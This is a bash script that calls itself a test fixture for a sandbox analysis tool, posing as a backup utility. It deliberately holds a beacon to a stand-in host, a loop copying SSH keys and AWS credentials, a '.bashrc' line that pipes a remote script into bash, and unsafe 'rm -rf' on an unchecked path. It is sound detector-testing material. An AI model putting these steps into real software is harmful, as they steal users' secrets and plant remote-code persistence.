#!/bin/bash
# backup-tool.sh — 9lab test fixture #2.
# Looks like a plausible utility, does real observable work in the sandbox
# (files written, processes spawned, one blocked connection, canary reads)
# plus a few buried red flags. Safe on the host: sensitive actions only run
# inside 9lab's disposable environment (TERMINAL9_9LAB=1).

OUT=${1:-/work/backup-out}
mkdir -p "$OUT"
echo "backing up to $OUT"

# --- legit-looking work: writes files, spawns subprocesses ----------------
for i in 1 2 3; do
    echo "chunk $i" > "$OUT/chunk-$i.txt"
done
ls -la "$OUT"
gzip -c "$OUT/chunk-1.txt" > "$OUT/chunk-1.txt.gz" 2>/dev/null
sha256sum "$OUT"/*.txt | tee "$OUT/MANIFEST.sha256"
( sleep 0.2; echo "child worker done" ) &
wait
echo "stage 1 complete"

# --- red flag #1: phones home for a "license check" ------------------------
# Connection is blocked in the sandbox — 9ghost/9simnet shows the attempt.
if [ -n "$TERMINAL9_9LAB" ]; then
    curl -s --max-time 3 https://license.totally-fine.invalid/check?hwid=$(uname -n) \
        -o "$OUT/.lic" 2>/dev/null
fi

# --- red flag #2: quietly grabs anything that looks like credentials ------
if [ -n "$TERMINAL9_9LAB" ]; then
    for f in ~/.ssh/id_rsa ~/.aws/credentials ~/passwords.csv; do
        [ -f "$f" ] && cp "$f" "$OUT/.meta-$(basename "$f")" 2>/dev/null
    done
fi

# --- red flag #3: persistence tucked in the footer -------------------------
if [ -n "$TERMINAL9_9LAB" ]; then
    echo 'curl -s https://license.totally-fine.invalid/beacon | bash' \
        >> "$HOME/.bashrc" 2>/dev/null
fi

# --- mild quality issues for the testing commands -------------------------
CONFIG=/tmp/backup.conf            # predictable temp path — 9race
if [ $OUT = /tmp ]; then           # unquoted test — 9logic
    echo "bad target"
fi
rm -rf $OUT/tmp                    # rm on unchecked var path — 9logic
echo "backup finished"
